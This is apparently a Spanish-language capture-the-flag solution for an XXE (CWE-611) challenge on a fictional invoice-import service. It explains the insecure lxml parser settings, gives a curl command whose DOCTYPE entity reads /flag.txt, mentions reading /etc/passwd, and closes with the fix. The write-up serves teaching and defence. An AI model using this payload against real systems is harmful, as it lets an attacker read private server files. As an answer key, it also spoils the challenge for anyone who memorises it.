# Solución: XXE: lectura de archivos

## Vulnerabilidad

Inyección de entidades externas XML (XXE, CWE-611). La aplicación (una importación ficticia de facturas
de NovaFactura S.L.) procesa el cuerpo de `POST /import` como XML con un parser `lxml` configurado de
forma insegura: `load_dtd=True`, `resolve_entities=True` y `no_network=False`. Un `DOCTYPE` puede
declarar una entidad que apunte a un fichero local; el parser la sustituye por el contenido del fichero
y la aplicación devuelve todo el texto del documento.

## Herramientas

`curl` (o la propia página, que tiene un área de texto para pegar el XML).

## Pasos

1. Envía la factura de ejemplo de la página: la respuesta repite los textos del documento.
2. Declara una entidad externa que lea la flag y úsala dentro de un elemento:

   ```bash
   curl -X POST http://<IP>/import -H 'Content-Type: application/xml' --data-binary \
     '<?xml version="1.0"?><!DOCTYPE factura [<!ENTITY e SYSTEM "file:///flag.txt">]><factura><cliente>&e;</cliente></factura>'
   ```

3. La respuesta "Documento XML procesado correctamente." incluye el contenido de `/flag.txt`. Con
   `file:///etc/passwd` se comprueba igual que se puede leer cualquier fichero accesible al proceso.

## La flag

Cambia en cada instancia: tiene la forma `CTF{..._<16 caracteres hexadecimales>}`.

## Cómo se corrige

Desactivar DTD y entidades externas en el parser (`etree.XMLParser(resolve_entities=False,
load_dtd=False, no_network=True)`) o usar `defusedxml`.
